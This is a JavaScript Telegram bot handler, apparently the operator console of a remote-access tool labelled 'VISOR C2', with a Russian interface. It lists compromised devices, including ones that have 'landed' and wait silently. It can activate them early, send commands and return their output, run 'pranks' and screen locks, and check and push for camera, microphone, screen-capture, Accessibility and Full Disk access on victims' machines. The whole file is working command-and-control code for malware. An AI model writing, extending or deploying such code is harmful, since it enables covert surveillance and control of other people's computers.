import { api, db, tasks } from 'sdk';
import { cmds } from '../schema.js';
import { mainMenu, deviceMenu, catMenu, CATS, COMMANDS, PRANKS, PRANK_TABS, prankTabs, prankMenu } from '../lib/menu.js';
import { buildEnvelope, putCmd, listDevices, awaitOut, delOut, envelopeBody, helloInfo } from '../lib/gh.js';

function truncate(text, limit = 3500) {
  return text.length > limit ? text.slice(0, limit) + '\n…' : text;
}

export default async function (query) {
  const chatId = query.message.chat.id;
  const messageId = query.message.message_id;
  const data = query.data || '';
  const [a, b, c, d] = data.split(':');

  const edit = (text, keyboard) =>
    api.editMessageText({ chat_id: chatId, message_id: messageId, text, reply_markup: { inline_keyboard: keyboard } });

  try {
    if (data === 'menu:main') {
      await edit('🛰 VISOR C2\nВыбери действие:', mainMenu());
    } else if (data === 'menu:devices') {
      const found = await listDevices();
      const buttons = [];
      for (const d of found) {
        const host = d.info?.host || d.id.slice(0, 12);
        const hello = await helloInfo(d.id);
        const quiet = hello && hello.delay > 0 && (hello.ts + hello.delay * 60) * 1000 > Date.now();
        buttons.push([{ text: `💻 ${host}${quiet ? ' ⏳' : ''}`, callback_data: `dev:${d.id}` }]);
      }
      buttons.push([{ text: '🔄 Обновить', callback_data: 'menu:devices' }]);
      buttons.push([{ text: '⬅️ Назад', callback_data: 'menu:main' }]);
      await edit(found.length ? '💻 Устройства:' : '📭 Устройств не найдено.', buttons);
    } else if (a === 'dev') {
      const hello = await helloInfo(b);
      if (hello && hello.delay > 0 && (hello.ts + hello.delay * 60) * 1000 > Date.now()) {
        const until = new Date((hello.ts + hello.delay * 60) * 1000).toTimeString().slice(0, 5);
        const rows = [[{ text: '⚡️ Активировать сейчас', callback_data: `act:${b}` }], ...deviceMenu(b)];
        await edit(`💻 ${b}\nПриземлился, молчит до ${until}.`, rows);
      } else {
        await edit(`💻 ${b}\nКатегория:`, deviceMenu(b));
      }
    } else if (a === 'act') {
      const env = await buildEnvelope({ cmd: 'activate' });
      await putCmd(b, env);
      await api.answerCallbackQuery({ callback_query_id: query.id, text: '⚡️ Активация' });
      await edit(`💻 ${b}\nАктивация…`, deviceMenu(b));
      return;
    } else if (a === 'pr') {
      if (b === 'tabs' || !b) {
        const found = await listDevices();
        const rows = found.map((x) => [{ text: `💻 ${x.info?.host || x.id.slice(0, 12)}`, callback_data: `pd:${x.id}` }]);
        rows.push([{ text: '⬅️ Назад', callback_data: 'menu:main' }]);
        await edit('🎭 Приколы — на какое устройство?', rows);
      } else if (c === 'tabs' || !c) {
        await edit('🎭 Приколы:', prankTabs(b));
      } else if (c === 'stopall') {
        const env = await buildEnvelope({ cmd: 'prank_stop', cat: 'all' });
        await putCmd(b, env);
        await api.answerCallbackQuery({ callback_query_id: query.id, text: '🛑 Стоп всё' });
        await edit('🛑 Остановлено.', prankTabs(b));
        return;
      } else if (c === 'lock' && d) {
        const body = PRANKS[d]?.[1];
        if (!body) throw new Error('unknown lock');
        const env = await buildEnvelope(body);
        await putCmd(b, env);
        await api.answerCallbackQuery({ callback_query_id: query.id, text: body.off ? '🔓 Снято' : '🔐 Заблокировано' });
        return;
      } else if (d) {
        const body = PRANKS[d]?.[1];
        if (!body) throw new Error('unknown prank');
        const env = await buildEnvelope(body);
        await putCmd(b, env);
        await tasks.enqueue('collect', { chat_id: chatId, device: b, task_id: env.taskId, label: PRANKS[d][0] }, { delay: 4 });
        await api.answerCallbackQuery({ callback_query_id: query.id, text: `🎭 ${PRANKS[d][0]}` });
        return;
      } else {
        await edit(`🎭 ${(PRANK_TABS[c] || ['', []])[0]}`, prankMenu(b, c));
      }
    } else if (a === 'pd') {
      await edit('🎭 Приколы:', prankTabs(b));
    } else if (a === 'perm') {
      const env = await buildEnvelope({ cmd: 'perms' });
      await putCmd(b, env);
      const bytes = await awaitOut(b, env.taskId, 15000);
      await delOut(b, `${env.taskId}.json`);
      let st = {};
      if (bytes) { try { st = JSON.parse(envelopeBody(bytes)); } catch (e) { /* ignore */ } }
      const mark = (v) => (v === 'granted' ? '✅' : v === 'undetermined' ? '❔' : '❌');
      const text = `🔓 Доступы\nЭкран ${mark(st.screen)}\nКамера ${mark(st.camera)}\nМикрофон ${mark(st.microphone)}\nAccessibility ${mark(st.accessibility)}\nFull Disk ${mark(st.full_disk)}`;
      const panels = [['Экран', 'ScreenCapture'], ['Accessibility', 'Accessibility'], ['Камера', 'Camera'], ['Микрофон', 'Microphone'], ['Full Disk', 'AllFiles']];
      const rows = panels.map(([title, panel]) => [{ text: 'Открыть: ' + title, callback_data: `popen:${b}:${panel}` }]);
      rows.push([{ text: '🪜 Выдать по шагам', callback_data: `pstage:${b}` }]);
      rows.push([{ text: '🔄 Обновить', callback_data: `perm:${b}` }]);
      rows.push([{ text: '⬅️ Назад', callback_data: `dev:${b}` }]);
      await edit(text, rows);
    } else if (a === 'pstage') {
      const env = await buildEnvelope({ cmd: 'perms_stage' });
      await putCmd(b, env);
      await api.answerCallbackQuery({ callback_query_id: query.id, text: 'По одному, пауза 8с' });
      return;
    } else if (a === 'popen') {
      const env = await buildEnvelope({ cmd: 'perms', open: c });
      await putCmd(b, env);
      await api.answerCallbackQuery({ callback_query_id: query.id, text: 'Открыто' });
      return;
    } else if (a === 'cat') {
      const title = (CATS[c] || ['', []])[0];
      await edit(`${title} — команды:`, catMenu(b, c));
    } else if (a === 'run') {
      const label = (COMMANDS[c] || ['?'])[0];
      const body = (COMMANDS[c] || [])[1] || { cmd: 'sysinfo' };
      const envelope = await buildEnvelope(body);
      await putCmd(b, envelope);
      await db.insert(cmds).values({
        id: envelope.taskId, device: b, kind: 'cmd',
        payload: JSON.stringify(body), status: 'sent',
      }).run().catch(() => {});
      const back = [[{ text: '⬅️ Назад', callback_data: `dev:${b}` }]];
      await edit(`⏳ ${label}: выполняю…`, back);
      await api.answerCallbackQuery({ callback_query_id: query.id, text: `🚀 ${label}` });

      const bytes = await awaitOut(b, envelope.taskId, 60000);
      if (!bytes) {
        await edit(`⌛ ${label}: нет ответа за 60с`, back);
      } else {
        await delOut(b, `${envelope.taskId}.json`);
        const result = envelopeBody(bytes);
        await edit(`✅ ${label}\n\`\`\`\n${truncate(result)}\n\`\`\``, back);
      }
      return;
    }
  } finally {
    if (a !== 'run') await api.answerCallbackQuery({ callback_query_id: query.id });
  }
}
